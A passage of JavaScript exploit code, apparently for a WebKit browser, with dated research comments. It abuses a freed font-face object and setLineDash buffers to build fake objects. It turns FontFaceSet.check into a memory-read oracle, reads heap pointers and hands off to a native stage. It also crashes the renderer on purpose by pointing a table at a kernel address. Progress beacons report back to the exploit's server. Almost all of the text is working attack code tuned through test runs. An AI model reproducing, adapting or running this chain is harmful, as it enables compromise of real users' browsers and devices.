      throw new Error('SPLIT_REFCOUNT_TAIL');
    const tail1 = split_tail_dash(read_target_1);
    if (!tail1) throw new Error('WEAKPTR_TARGET_NOT_ENCODABLE');
    // Research fork 2026-12-07: DASH_PROBE instead of FAKE_PROPERTIES — the
    // same empty A, plus the three subnormal graph words and the proof marker
    // parked in the unused doubles. The shape check below is what
    // exact_fake_properties() checked; sub_ok records whether the subnormal
    // words and the marker survived the setLineDash → getLineDash round trip.
    properties_context.setLineDash(DASH_PROBE);
    source_context.setLineDash(tail1);
    const probe_words = dash_words(idx + 4);
    if (
      !probe_words ||
      !bits_match(probe_words[0], 0x00000100, 0x00100008) ||
      !bits_match(probe_words[1], 0, 0) ||
      !bits_match(probe_words[2], 0, 0) ||
      !bits_match(probe_words[4], 0, 0) ||
      !bits_match(probe_words[6], 0, 0) ||
      !bits_match(probe_words[8], 0, 0) ||
      !bits_match(probe_words[9], 0, 0) ||
      !exact_split_tail(source_context.getLineDash(), read_target_1)
    )
      throw new Error('FIRST_CARRIER_ENCODING');
    sub_ok =
      bits_match(probe_words[3], 0x74, 0x78) &&
      bits_match(probe_words[5], 0x100, 0x120) &&
      bits_match(probe_words[7], DASH_PROOF_FROM, DASH_PROOF_TO);
    beacon(
      'DASH_PROBE',
      'sub=' +
        (sub_ok ? 1 : 0) +
        '|w3=' +
        hex32(probe_words[3].hi) +
        hex32(probe_words[3].lo) +
        '|w5=' +
        hex32(probe_words[5].hi) +
        hex32(probe_words[5].lo) +
        '|w7=' +
        hex32(probe_words[7].hi) +
        hex32(probe_words[7].lo),
    );
    flush_beacons();
    configure_map_face(packed_properties);
    target.family = family_name;
    font_css = '1em "' + family_name + '"';
    const fp = read_qword(winner_view, FAMILY_OFFSET);
    // Research fork 2026-12-06: third heap-window check — widen to 64MB to
    // match (~line 677, ~1152); post-reboot fp lands above 0x1002000000
    // (heap grew), which threw FAMILY_BOOTSTRAP → PACKED_CLEANUP_UNSAFE.
    if (String(target.family) !== family_name || fp < 0x1000000000 || fp > 0x1004000000) throw new Error('FAMILY_BOOTSTRAP');
    add_attempted = true;
    font_sets[2].add(target);
    registered = font_sets[2].has(target) === true;
    if (!registered) throw new Error('CONSUMER_REGISTRATION');

    // Research fork 2026-12-07: prove the two packed buffers are where the
    // model says BEFORE anything dereferences them, and prove the graph bytes
    // survive in MEMORY — all through the range oracle (it reads 8 bytes at an
    // address we choose and answers "is code point c inside [from, to]").
    //   from_is(ptr, v): u32[ptr]   == v exactly (v inside, v-1 outside)
    //   to_is(ptr, v):   u32[ptr+4] == v exactly (v inside, v+1 outside)
    // Every v and v±1 below is a valid code point (<= 0x10FFFF).
    // Each helper points the range at `ptr` itself, then asks.
    const range_at = (ptr) => {
      put64(winner_view, RANGE_POINTER_OFFSET, ptr);
      put32(winner_view, RANGE_CAPACITY_OFFSET, 1);
      put32(winner_view, RANGE_SIZE_OFFSET, 1);
    };
    const graph_mode_candidate = () => (dash_ok ? 'dash' : 'stage');
    const from_is = (ptr, v) => {
      range_at(ptr);
      return font_sets[2].check(font_css, scalar_string(v)) === false && font_sets[2].check(font_css, scalar_string(v - 1)) === true;
    };
    const to_is = (ptr, v) => {
      range_at(ptr);
      return font_sets[2].check(font_css, scalar_string(v)) === false && font_sets[2].check(font_css, scalar_string(v + 1)) === true;
    };
    const S_ = packed_source,
      P_ = packed_properties;
    // packed_properties + 56 = the probe's proof double {DASH_PROOF_FROM, DASH_PROOF_TO}
    addr_p = from_is(P_ + 56, DASH_PROOF_FROM) && to_is(P_ + 56, DASH_PROOF_TO);
    // packed_source = tail1's first double {SPLIT_LEN, lo(target)} → u32 == 16
    addr_s = from_is(S_, SPLIT_LEN);
    // memory-side subnormal tests: probe words 3 and 5 are subnormal doubles
    // that are also ranges ([0x74, 0x78] and [0x100, 0x120])
    mem_sub = from_is(P_ + 24, 0x74) && to_is(P_ + 24, 0x78);
    mem_sub5 = from_is(P_ + 40, 0x100) && to_is(P_ + 40, 0x120);
    clear_ranges();
    dash_ok = mem_sub && mem_sub5 && addr_p && addr_s;
    beacon(
      'DASH_PROOF',
      'p=' + (addr_p ? 1 : 0) + '|s=' + (addr_s ? 1 : 0) + '|mem=' + (mem_sub ? 1 : 0) + '|mem5=' + (mem_sub5 ? 1 : 0) + '|rb=' + (sub_ok ? 1 : 0) +
        '|js=' + (jssub ? 1 : 0) + '|P=0x' + hex64(packed_properties) + '|S=0x' + hex64(packed_source),
    );
    flush_beacons();
    // Neither mode is safe on an unproven packed address: the face already
    // points at packed_properties, and B (both modes) sits at packed_source-4.
    // The original chain used both unproven; this is the first time it can
    // tell. Clean exit — the cleanup below restores everything it touched.
    if (!addr_p || !addr_s)
      throw new Error('PACKED_ADDRESS_UNPROVEN|p=' + (addr_p ? 1 : 0) + '|s=' + (addr_s ? 1 : 0) + '|idx=' + idx + '|br=' + plan.branch);

    // Dash graph verification through the oracle, on MEMORY.
    //   A   @P:  header {0x100, 0x00100008}; size (+20) == 1 and C's id 0x74
    //            (the range at P+20 is {size, id})
    //   C→V @P+8: a pointer is {lo, 0x10}: lo > 0x10, so the range at P+8 is
    //            empty and can never be tested. Two 4-byte windows over it
    //            are testable because capacity (P+16) is 0x00100104:
    //            P+10 = {lo bits 16..31 | 0x10 << 16, 0x01040000} and
    //            P+11 = {lo byte 3 | 0x10 << 8, 0x10010400}.
    //   V   @P+40: +0 through the range at P+36 = {V→B.hi, V+0}; +4 through
    //            P+44 = {V+4, B.lo}
    //   V→B @P+48: window P+50 = {lo bits 16..31 | 0x10 << 16, 0x77070000}
    //            (the proof double follows, so "to" is large)
    //   B   @S-4: ref 2 (range at S-4), len 16 (addr_s), ptr.hi 0x10 and
    //            flags 0x00100004 (range at S+8)
    // Not covered: the low 16 bits of each pointer (no window makes them a
    // code point). The device zeroes whole doubles, and bits 16..63 of both
    // pointers are proven, so they are as written.
    const dash_graph_proven = () => {
      const byte3 = (v) => Math.floor((v % 4294967296) / 16777216) & 0xff;
      const c_top = (0x10 << 8) | byte3(P_ + 40); // u32 at P+11
      const c_mid = (Math.floor(((P_ + 40) % 4294967296) / 65536) & 0xffff) | 0x100000; // u32 at P+10
      const b_mid = (Math.floor(((S_ - 4) % 4294967296) / 65536) & 0xffff) | 0x100000; // u32 at P+50
      let ok = from_is(P_, 0x100) && to_is(P_, 0x00100008);
      ok = ok && from_is(P_ + 20, 1) && to_is(P_ + 20, 0x74);
      ok = ok && from_is(P_ + 10, c_mid) && from_is(P_ + 11, c_top);
      ok = ok && from_is(P_ + 36, 0x10) && to_is(P_ + 36, 0x100);
      ok = ok && from_is(P_ + 44, 20);
      ok = ok && from_is(P_ + 50, b_mid);
      ok = ok && from_is(S_ - 4, 2);
      ok = ok && from_is(S_ + 8, 0x10) && to_is(S_ + 8, SPLIT_FLAGS);
      clear_ranges();
      return ok;
    };
    // V's cssText "cached" bit (byte V+4 |= 0x80): 20 → 0x94. Range at P+44
    // is {V+4, B.lo}, so from_is(P+44, 0x94) reads it from memory.
    const dash_v_cached = () => from_is(P_ + 44, 0x94);

    // Bounds were only a stage-path requirement (see the then-job). The
    // planned cells may lie outside the chunk, so never aim the oracle at
    // them in that case.
    if (early_bounds_fail && graph_mode_candidate() !== 'dash')
      throw new Error('INCONCLUSIVE_THENABLE_STAGE_BOUNDS|br=' + plan.branch + '|idx=' + idx);
    let marker_ok = true;
    let marker_fail = -1;
    let marker_want = 0;
    for (let mi = 0; !early_bounds_fail && mi < 12; mi++) {
      const mp = plan.all_bases[mi] + 20 + MARKER_OFFSET;
      if (!range_exact(font_css, queries[mi].one, mp) || !range_exact(font_css, queries[mi].two, mp + 8)) {
        marker_ok = false;
        marker_fail = mi;
        marker_want = mp;
        break;
      }
    }
    clear_ranges();
    if (!marker_ok) {
      const found = [];
      // Research fork 2026-12-06: ±6→±3 — the 13-candidate scan (13 phase
      // plans) OOM-ed WebContent right after STRING_SCAN (run died with no
      // verdict = reload, not a check fail). The string lands AT the planned
      // idx (1578==1578), so the correct stage is within ±3; 7 plans cut the
      // spike ~46%.
      for (let g = idx - 3; g <= idx + 3; g++) {
        if (g < 0 || g + 5 >= STREAM_PAIR_COUNT) continue;
        const candidate = shift_plan(make_phase_plan(plan.branch, plan.page0, g), bake_k);
        let candidate_ok = true;
        for (let mi = 0; candidate_ok && mi < 12; mi++) {
          const mp = candidate.all_bases[mi] + 20 + MARKER_OFFSET;
          if (!range_exact(font_css, queries[mi].one, mp) || !range_exact(font_css, queries[mi].two, mp + 8)) candidate_ok = false;
        }
        clear_ranges();
        if (candidate_ok) found.push(g);
      }
      // Research fork 2026-12-06 (battery 5): ADOPT the closest validated
      // candidate instead of throwing — the measured idx drifts up to ±3 from
      // the true string placement (observed idx=1544 vs string@1547), and the
      // scan already validated g_best's 12 markers. Downstream only reads
      // plan.graph_skip + plan.branch (both set by make_phase_plan), so
      // re-derive the plan at g_best and continue rather than fail the run.
      if (found.length) {
        const g_best = found.reduce((a, b) => (Math.abs(b - idx) < Math.abs(a - idx) ? b : a));
        const adopted = shift_plan(make_phase_plan(plan.branch, plan.page0, g_best), bake_k);
        adopted.winner = plan.winner;
        adopted.victim_table = plan.victim_table;
        adopted.wrapper = plan.wrapper;
        adopted.all_chars = plan.all_chars;
        plan = adopted;
        marker_state = 'adopt';
        beacon('STAGE_ADOPT', 'idx=' + idx + '|adopted=' + g_best + '|tried=' + found.join(','));
      } else {
        // Research fork 2026-12-07: CELL-level scan. The pair scan steps two
        // cells at a time, so it can never see an odd shift — which is
        // exactly what "mi=0|match=none" produces (7/7 runs on 2026-12-07).
        // Probe marker 0 one cell at a time around the planned position
        // (0, +1, -1, +2, -2, ...) and, from a hit, check all 12 markers.
        // The window stays inside the strings' page plus at most 24 cells
        // of the page above it (older allocations): both hold spray cells,
        // so every probed address is mapped. A wrong cell costs one check.
        const ord0 = plan.ordinal;
        const slot = ord0 % 204;
        const k_min = -slot - 24,
          k_max = 203 - slot;
        let first_hit = null;
        scan_k = null;
        scan_mask = 0;
        for (let n = 0; n <= 2 * 203 + 48; n++) {
          const k = n === 0 ? 0 : n % 2 === 1 ? (n + 1) / 2 : -n / 2;
          if (k > k_max) continue;
          if (k < k_min) break;
          const mp = lattice_cell(plan.page0, ord0 + k) + 20 + MARKER_OFFSET;
          if (!range_exact(font_css, queries[0].one, mp) || !range_exact(font_css, queries[0].two, mp + 8)) continue;
          let mask = 0;
          for (let mi = 0; mi < 12 && k + mi <= k_max; mi++) {
            const q = lattice_cell(plan.page0, ord0 + k + mi) + 20 + MARKER_OFFSET;
            if (range_exact(font_css, queries[mi].one, q) && range_exact(font_css, queries[mi].two, q + 8)) mask |= 1 << mi;
          }
          clear_ranges();
          if (mask === 0xfff) {
            scan_k = k;
            scan_mask = mask;
            break;
          }
          if (first_hit === null) first_hit = k + ':' + mask.toString(16);
        }
        clear_ranges();
        scan_partial = first_hit === null ? 'none' : first_hit;
        marker_state = scan_k === null ? 'none' : 'cell';
        beacon(
          'MARKER_SCAN',
          'ord=' + ord0 + '|cell=' + (scan_k === null ? 'none' : scan_k) + '|mask=' + scan_mask.toString(16) + '|partial=' + scan_partial + '|min=' + k_min + '|max=' + k_max,
        );
        flush_beacons();
        if (scan_k !== null) plan = shift_plan(plan, scan_k);
      }
    } else marker_state = early_bounds_fail ? 'bounds' : 'ok';
    // Research fork 2026-12-07: choose the bootstrap graph.
    //
    //   dash  — page-relative (A/C/V in the properties buffer, B in the
    //           source buffer). Independent of where the stage strings
    //           landed and of the calibration index, so the whole
    //           marker / adopt / WEAKPTR failure class does not apply.
    //           Entered only with both packed buffers proven at their
    //           modelled addresses AND two subnormal probe words proven intact
    //           in MEMORY (the oracle, not getLineDash — this device zeroes
    //           subnormals on read-back only).
    //   stage — the original graphs through the stage strings. A link baked
    //           as "payload of cell t" (early plan) lands on physical cell
    //           t + s, with s = 2·d − k: d = measured − early index (pairs
    //           = 2 cells), k = the cell shift found by the marker scan.
    //           s = 0 → original nodes, s = +2 → second-slot aux graph.
    const early_idx = plan.branch === 'dash' ? early_dash_index : early_string_index;
    d_eff = plan.cal_index - early_idx;
    const k_eff = (plan.cell_shift || 0) - bake_k; // offset NOT explained by the bake table
    const s_eff = 2 * d_eff - k_eff;
    graph_mode = dash_ok ? 'dash' : 'stage';
    if (graph_mode === 'dash') {
      a_first = packed_properties;
      a_second = packed_properties;
      decode1_v = -1;
      decode2_v = -1;
    } else if (marker_state === 'none') {
      throw new Error(
        'STAGE_ADDRESS_VALIDATION|mi=' +
          marker_fail +
          '|want=0x' +
          hex64(marker_want) +
          '|idx=' +
          idx +
          '|match=none|sub=' +
          (sub_ok ? 1 : 0) +
          '|ap=' +
          (addr_p ? 1 : 0) +
          '|as=' +
          (addr_s ? 1 : 0),
      );
    } else {
      aux_path = s_eff === 2;
      if (s_eff !== 0 && !aux_path)
        throw new Error('WEAKPTR_SHIFT_UNSUPPORTED|s=' + s_eff + '|d=' + d_eff + '|k=' + k_eff + '|idx=' + idx + '|plan=' + plan.cal_index);
      if (aux_path) {
        if (plan.branch === 'dash') {
          a_first = plan.all_bases[0] + 20 + 16;
          a_second = plan.all_bases[1] + 20 + 16;
          decode1_v = 9;
          decode2_v = 6;
        } else {
          a_first = plan.all_bases[6] + 20 + 16;
          a_second = plan.all_bases[7] + 20 + 16;
          decode1_v = 3;
          decode2_v = 0;
        }
      } else {
        a_first = plan.all_bases[plan.graph_skip + 2] + 20;
        a_second = plan.all_bases[plan.graph_skip + 5] + 20;
        decode1_v = plan.graph_skip;
        decode2_v = plan.graph_skip + 3;
      }
    }
    beacon(
      'STAGE_VALIDATE',
      `branch=${plan.branch}|mode=${graph_mode}|sub=${sub_ok ? 1 : 0}|ap=${addr_p ? 1 : 0}|as=${addr_s ? 1 : 0}|mk=${marker_state}|bf=${early_bounds_fail ? 1 : 0}|bk=${bake_k}|k=${k_eff}|s=${s_eff}|checks=72|V1=0x${hex64(loc[0].payload)}|C1=0x${hex64(loc[1].payload)}|A1=0x${hex64(loc[2].payload)}|V2=0x${hex64(loc[3].payload)}|C2=0x${hex64(loc[4].payload)}|A2=0x${hex64(loc[5].payload)}|emitBeacon=0x${hex64(packed_source - 4)}` +
        `|idx=${idx}|plan=${plan.cal_index}|d=${d_eff}|aux=${aux_path ? 1 : 0}|aFirst=0x${hex64(a_first)}|aSecond=0x${hex64(a_second)}|v1=${decode1_v}|v2=${decode2_v}|ms=${now_ms() - t_enter}`,
    );
    // Research fork 2026-12-07: flush at every stage boundary. The original
    // chain buffered everything until settle(), so a process that died
    // anywhere after SPLIT_TARGET left no trace of how far it got (84% of
    // stage runs in host.log ended this way).
    flush_beacons();

    // Research fork 2026-12-07 (dash mode): install the page-relative graph
    // over the probe — same context, same 10-double array, so the buffer
    // keeps its cell — then prove it IN MEMORY through the oracle before
    // target.display dereferences anything.
    if (graph_mode === 'dash') {
      dash_graph = dash_graph_words(packed_properties, packed_source - 4);
      properties_context.setLineDash(dash_graph);
      if (!dash_graph_proven()) throw new Error('DASH_GRAPH_UNPROVEN');
    }
    put64(winner_view, PROPERTY_POINTER_OFFSET, a_first);
    put64(winner_view, PROPERTY_TAG_OFFSET, 0);
    display_1 = true;
    const _disp = String(target.display);
    if (graph_mode === 'dash') v_cached_1 = dash_v_cached();
    beacon(
      'WEAKPTR_PRE',
      't=' + typeof target.display + '|len=' + _disp.length + '|v=' + _disp.slice(0, 16) +
      '|p2=0x' + hex64(Number(a_first)) + '|rt1=0x' + hex64(Number(read_target_1)) +
      '|wrap=0x' + hex64(Number(plan.wrapper)) + '|ci=' + plan.cal_index + '|pg0=0x' + hex64(Number(plan.page0)) +
      '|d=' + d_eff + '|aux=' + (aux_path ? 1 : 0) + '|mode=' + graph_mode + '|vc1=' + (v_cached_1 ? 1 : 0) + '|ms=' + (now_ms() - t_enter),
    );
    flush_beacons();
    decoded_1 = decode_css_string(_disp);
    weak_ref = decoded_1 && decoded_1.length === 16 ? read_uint32(decoded_1, 0) : 0;
    weak_face = decoded_1 && decoded_1.length === 16 ? read_qword(decoded_1, 8) : 0;
    // Research fork 2026-12-06: heap-window checks widened to 64MB (match
    // ~677/~1152/~1301) — post-reboot these pointers land above 0x1002000000.
    if (weak_ref < 1 || weak_ref > 0x100000 || weak_face < 0x1000000000 || weak_face > 0x1004000000 || weak_face % 8 !== 0)
      throw new Error(
        'WEAKPTR_SHAPE_FIRST|len=' + (decoded_1 ? decoded_1.length : -1) +
        '|ref=' + weak_ref + '|face=0x' + hex64(Number(weak_face)),
      );

    read_target_2 = weak_face + 0x10;
    const tail2 = split_tail_dash(read_target_2);
    if (!tail2) throw new Error('BACKING_TARGET_NOT_ENCODABLE');
    source_context.setLineDash(tail2);
    if (!exact_split_tail(source_context.getLineDash(), read_target_2)) throw new Error('SECOND_CARRIER_ENCODING');
    clear_ranges();
    if (graph_mode === 'dash') {
      // Re-install the graph so V's cached bit is clear for the second read
      // (the stage path uses a second V node for the same reason), and
      // re-prove content and address.
      properties_context.setLineDash(dash_graph);
      if (!dash_graph_proven()) throw new Error('DASH_GRAPH_UNPROVEN_2');
    }
    put64(winner_view, PROPERTY_POINTER_OFFSET, a_second);
    put64(winner_view, PROPERTY_TAG_OFFSET, 0);
    display_2 = true;
    decoded_2 = decode_css_string(String(target.display));
    if (graph_mode === 'dash') v_cached_2 = dash_v_cached();
    if (!decoded_2 || decoded_2.length !== 16) throw new Error('SECOND_DECODE');
    backing = read_qword(decoded_2, 0);
    loaded_promise = read_qword(decoded_2, 8);
    if (
      backing < 0x1000000000 ||
      backing > 0x1004000000 ||
      backing % 8 !== 0 ||
      loaded_promise < 0x1000000000 ||
      loaded_promise > 0x1004000000 ||
      loaded_promise % 8 !== 0
    )
      throw new Error('BACKING_SHAPE_SECOND');
    beacon(
      'DECODE2',
      'backing=0x' + hex64(Number(backing)) + '|promise=0x' + hex64(Number(loaded_promise)) +
        '|ref=' + weak_ref + '|d=' + d_eff + '|aux=' + (aux_path ? 1 : 0) + '|mode=' + graph_mode + '|vc2=' + (v_cached_2 ? 1 : 0) + '|ms=' + (now_ms() - t_enter),
    );
    flush_beacons();

    read_target_3 = backing + ID_OFFSET;
    packed_snapshot = snapshot_carrier();
    marker_expected = packed_snapshot.slice(ID_OFFSET, ID_OFFSET + 16);
    if (read_uint32(marker_expected, 0) !== (0x63000000 + early_winner) >>> 0) throw new Error('WINNER_MARKER_ID_PRE');
    for (let mk = 4; mk < 16; mk++) if (marker_expected[mk] !== 0) throw new Error('WINNER_MARKER_TAIL_PRE');
    try {
      pack_read_graph(backing, read_target_3, 16);
      if (!exact_packed_graph(backing, read_target_3)) throw new Error('PACKED_GRAPH_ENCODING');
      packed_before = snapshot_carrier();
      decoded_3 = decode_css_string(String(target.display));
      packed_after = snapshot_carrier();
      v_cached_3 = only_packed_v_cached_bit_changed(packed_before, packed_after);
    } finally {
      restore_carrier(packed_snapshot);
      packed_restored = carrier_matches(packed_snapshot);
    }
    if (!packed_restored) throw new Error('PACKED_CARRIER_RESTORE');
  } catch (e) {
    err = e;
  }
  try {
    clear_ranges();
    // Dash mode: hand the face back the EMPTY A before the set deletes it
    // (CSSFontFaceSet::remove re-reads fontSelectionDescription()), exactly
    // the state the original flow had here.
    if (graph_mode === 'dash') properties_context.setLineDash(DASH_PROBE);
    put64(winner_view, PROPERTY_POINTER_OFFSET, packed_properties);
    put64(winner_view, PROPERTY_TAG_OFFSET, 0);
    let owns = false,
      del_ok = false,
      still = add_attempted;
    if (add_attempted) {
      owns = font_sets[2].has(target) === true;
      if (owns) del_ok = font_sets[2].delete(target) === true;
      still = font_sets[2].has(target) === true;
    }
    detached = !still && (!owns || del_ok);
    if (detached) {
      clear_clients();
      properties_context.setLineDash(DASH);
      source_context.setLineDash(DASH);
      restore_carrier(carrier_snapshot);
      let stable = stage_strings.length === before.length;
      for (let si = 0; stable && si < stage_strings.length; si++) {
        const now = string_bytes(stage_strings[si]);
        // Research fork 2026-12-07: witness cells follow the graph actually
        // used (decode1_v / decode2_v = original cells on the shift-0 path).
        if (si === decode1_v && display_1) {
          v_cached_1 = only_v_cached_bit_changed(before[si], now);
          stable = v_cached_1 || bytes_equal(before[si], now);
        } else if (si === decode2_v && display_2) {
          v_cached_2 = only_v_cached_bit_changed(before[si], now);
          stable = v_cached_2 || bytes_equal(before[si], now);
        } else stable = bytes_equal(before[si], now);
      }
      marker_after = snapshot_carrier().slice(ID_OFFSET, ID_OFFSET + 16);
      const source_host_after = string_bytes(spray_strings[idx + 5]);
      cleanup_carrier = carrier_matches(carrier_snapshot);
      cleanup_base4 = exact_baseline(dash_words(idx + 4));
      cleanup_base5 = exact_baseline(dash_words(idx + 5));
      cleanup_source = bytes_equal(source_host_before, source_host_after);
      cleanup_marker = bytes_equal(marker_expected, marker_after);
      cleanup_safe = cleanup_carrier && cleanup_base4 && cleanup_base5 && stable && cleanup_source && cleanup_marker;
    }
  } catch (e2) {
    cleanup_error = e2;
  }
  if (!cleanup_safe) {
    verdict(
      'PACKED_CLEANUP_UNSAFE|err=' +
        (err ? String(err.message || err.name).slice(0, 90) : 'none') +
        '|cerr=' +
        (cleanup_error ? String(cleanup_error.message || cleanup_error.name).slice(0, 40) : 'none') +
        '|add=' +
        (add_attempted ? 1 : 0) +
        '|reg=' +
        (registered ? 1 : 0) +
        '|det=' +
        (detached ? 1 : 0) +
        '|car=' +
        (cleanup_carrier ? 1 : 0) +
        '|b4=' +
        (cleanup_base4 ? 1 : 0) +
        '|b5=' +
        (cleanup_base5 ? 1 : 0) +
        '|src=' +
        (cleanup_source ? 1 : 0) +
        '|mk=' +
        (cleanup_marker ? 1 : 0),
      'fail',
    );
    return;
  }
  beacon(
    'PACKED_SELF_READ',
    `branch=${plan.branch}|idx=${idx}|weakTarget=0x${hex64(read_target_1)}|backingTarget=0x${hex64(read_target_2)}|backing=0x${hex64(backing)}|markerTarget=0x${hex64(read_target_3)}|markerExpected=${marker_expected ? hex_bytes(marker_expected) : 'none'}|markerRead=${decoded_3 ? hex_bytes(decoded_3) : 'decode-fail'}|packedA=0x${hex64(backing + PACK_NODE_A)}|packedRestored=${packed_restored ? 1 : 0}|checks=72|faceCleanup=1|cacheEntryRetained=1|oneLoadOnly=1` +
      `|d=${d_eff}|aux=${aux_path ? 1 : 0}|mode=${graph_mode}|mk=${marker_state}|vc=${v_cached_1 ? 1 : 0}${v_cached_2 ? 1 : 0}${v_cached_3 ? 1 : 0}|ms=${now_ms() - t_enter}`,
  );
  flush_beacons();
  if (cleanup_error) {
    verdict('PACKED_CLEANUP_EXCEPTION_SAFE|' + String(cleanup_error.message || cleanup_error.name).slice(0, 100), 'fail');
    return;
  }
  if (err) {
    verdict('PACKED_EXCEPTION_SAFE|' + String(err.message || err.name).slice(0, 100), 'fail');
    return;
  }
  if (!decoded_1 || decoded_1.length !== 16 || !decoded_2 || decoded_2.length !== 16 || !decoded_3 || decoded_3.length !== 16) {
    verdict(
      `PACKED_DECODE_INVALID|first=${decoded_1 ? decoded_1.length : -1}|second=${decoded_2 ? decoded_2.length : -1}|third=${decoded_3 ? decoded_3.length : -1}`,
      'fail',
    );
    return;
  }
  if (!v_cached_1 || !v_cached_2 || !v_cached_3) {
    verdict(
      'PACKED_CACHE_WITNESS_MISSING|first=' + (v_cached_1 ? 1 : 0) + '|second=' + (v_cached_2 ? 1 : 0) + '|third=' + (v_cached_3 ? 1 : 0),
      'fail',
    );
    return;
  }
  if (!bytes_equal(decoded_3, marker_expected)) {
    verdict('PACKED_MARKER_MISMATCH|expected=' + hex_bytes(marker_expected) + '|read=' + hex_bytes(decoded_3), 'fail');
    return;
  }
  boot_native_stage({
    backing: backing,
    weak_face: weak_face,
    loaded_promise: loaded_promise,
    packed_properties: packed_properties,
    family_name: family_name,
    properties_context: properties_context,
  }).catch((error) => verdict('STAGE_BOOT|' + String((error && error.message) || error).slice(0, 120), 'fail'));
}

//#endregion

//#region Entry
// Research fork 2026-12-07: page-relative milliseconds + page identity.
// host.log has no timestamps and its line order is unreliable (beacons of one
// flush arrive in any order), so every beacon carries its own clock:
// "|@<ms since navigation>|T<epoch ms of the page load>" (PAGE_T0 is defined
// in core.js, which main.js loads first).
function now_ms() {
  try {
    return Math.round(performance.now());
  } catch (e) {
    return -1;
  }
}

function beacon(tag, data) {
  if (beacon_count >= BEACON_CAPACITY) return;

  BEACON_TAGS[beacon_count] = tag;
  if (typeof data === 'string') {
    let page = '';
    if (typeof PAGE_T0 === 'number') page = '|T' + PAGE_T0;
    BEACON_DATA[beacon_count] = data + '|@' + now_ms() + page;
  } else BEACON_DATA[beacon_count] = data;
  beacon_count++;
}

// Research fork 2026-12-07 (batch #5): each flush is ONE request. host.log
// only shows what reached the server; in the fast "back, reopen" flow the
// page closed while ~110 single-record requests were still in flight and the
// tail — the survey results, queued last — was lost (a third of them). The
// body carries the queued records as
//     data0\n[LOG] beacon TAG1 data1\n[LOG] beacon TAG2 data2 …
// which host.py prints as one physical log line per record, so the log
// format is unchanged and the order inside a flush is now exact. Chunks stay
// far below the 64 KB sendBeacon limit; a refused chunk goes out record by
// record, as before.
const BEACON_CHUNK = 16384;
function flush_beacons() {
  const count = beacon_count;
  beacon_count = 0;

  const one = (i) => {
    try {
      navigator.sendBeacon(`/beacon/${BEACON_TAGS[i]}`, String(BEACON_DATA[i]).replace(/\n/g, ' '));
    } catch (error) {}
  };
  for (let i = 0; i < count; ) {
    let body = String(BEACON_DATA[i]).replace(/\n/g, ' ');
    let j = i + 1;
    while (j < count && body.length < BEACON_CHUNK) {
      body += '\n[LOG] beacon ' + BEACON_TAGS[j] + ' ' + String(BEACON_DATA[j]).replace(/\n/g, ' ');
      j++;
    }
    let accepted = false;
    try {
      accepted = navigator.sendBeacon(`/beacon/${BEACON_TAGS[i]}`, body) !== false;
    } catch (error) {}
    if (!accepted) {
      for (; i < j; i++) one(i);
    } else i = j;
  }
}

// Research fork 2026-12-07: one marker that is sent immediately.
function probe(tag, data) {
  beacon(tag, data);
  flush_beacons();
}

// Research fork 2026-12-07: process rotation. Batch #4: every dead page was
// a reload into a WebContent process that had already run the trigger (the
// freed CSSFontFace slot then lands on a foreign allocation more easily);
// every fresh-process load passed (6/6). main.js calls this from the unload
// handler, after the teardown beacons. It is the calibration op
// (font_sets[i].add(target) → CSSFontFace::addClient → m_clients.add) with
// the fake hash table pointing at a kernel address: the user-mode access
// faults, the process dies while the reload is already under way, and the
// reload gets a new process. Needs the trigger to have produced a winner
// (winner_view) and the face wrapper (target); otherwise it is a no-op and
// the next load runs warm, as before.
const ROTATE_TABLE = 0xffffffff80000000; // kernel text base: never readable from user mode
let rotate_tried = false;
function rotate_process() {
  if (rotate_tried) return;
  rotate_tried = true;
  if (typeof winner_view === 'undefined' || !winner_view) return;
  if (typeof target === 'undefined' || !target) return;
  if (typeof font_sets === 'undefined' || !font_sets) return;
  try {
    put64(winner_view, TABLE_OFFSET, ROTATE_TABLE);
    put32(winner_view, OP_COUNT_OFFSET, 0);
    put32(winner_view, MAX_OP_OFFSET, 512);
  } catch (ignore_fields) {
    return;
  }
  // A set that already holds the face returns without touching it; the first
  // one that does not is the fault.
  for (let i = 0; i < font_sets.length; i++) {
    try {
      font_sets[i].add(target);
    } catch (ignore_add) {}
  }
}

function verdict(value, kind) {
  settle(value, kind === 'pass');
}

function fail_after(ms) {
  setTimeout(() => {
    if (!terminal) verdict('INCONCLUSIVE_TIMEOUT', 'fail');
  }, ms);
}

function check_environment() {
  if (
    typeof FontFace === 'undefined' ||
    typeof FontFaceSet !== 'function' ||
    !document.fonts ||
    typeof document.fonts.load !== 'function' ||
    !FontFaceSet.prototype ||
    typeof FontFaceSet.prototype.add !== 'function' ||
    typeof FontFaceSet.prototype.has !== 'function' ||
    typeof FontFaceSet.prototype.delete !== 'function' ||
    typeof FontFaceSet.prototype.check !== 'function' ||
    typeof ArrayBuffer === 'undefined' ||
    typeof Uint8Array === 'undefined' ||
    typeof Uint32Array === 'undefined' ||
    typeof Float64Array === 'undefined' ||
    typeof TextEncoder === 'undefined' ||
    typeof TextDecoder === 'undefined' ||
    typeof BigInt === 'undefined' ||
    typeof DataView === 'undefined' ||
    typeof Promise === 'undefined' ||
    typeof atob === 'undefined'
  ) {
    verdict('MISSING_API', 'fail');
    return false;
  }

  return true;
}

function start_exploit() {
  if (started) return;
  started = true;

  // Research fork 2026-12-07 (batch #4): the six dead pages ended after
  // "trigger armed" with nothing else flushed, because LOAD_ENTER only left
  // with the next flush (run_preplaced_graph). Send it at once, together with
  // a second beacon back-to-back: "LOAD_ENTER arrived, T_LOAD2 did not" then
  // means the send itself is lethal, not a trigger step. T_GET marks the
  // entry of the then-getter (before the style element is removed, so before
  // anything is freed), T_RET the return of document.fonts.load, T_JOB the
  // start of the then-job. Nothing is sent between the free and the sprays.
  probe('LOAD_ENTER', 'arm=trigger');
  beacon('T_LOAD2', 'pair=1');
  flush_beacons();

  try {
    document.fonts.load('1em a, x', 'AB').then(
      (faces) => {
        if (terminal) return;
        loaded_faces = faces;
        resolved = true;
        beacon('RESOLVE', `faces=${faces ? faces.length : 'null'}`);
        scan();
      },
      (error) => {
        if (terminal) return;
        resolved = true;
        beacon('REJECT', String((error && error.message) || error));
        scan();
      },
    );
    probe('T_RET', 'then=' + then_getter_fired + '|fill=' + carrier_fill);
  } catch (error) {
    verdict('LOAD_EXCEPTION|' + error.name, 'fail');
  }

  setTimeout(() => {
    if (terminal || scan_started) return;

    if (!then_job_executed) {
      verdict('INCONCLUSIVE_NO_THENABLE_JOB|then=' + then_getter_fired + '|faces=' + carrier_fill, 'fail');
    } else if (then_getter_fired && carrier_fill) {
      scan();
    } else {
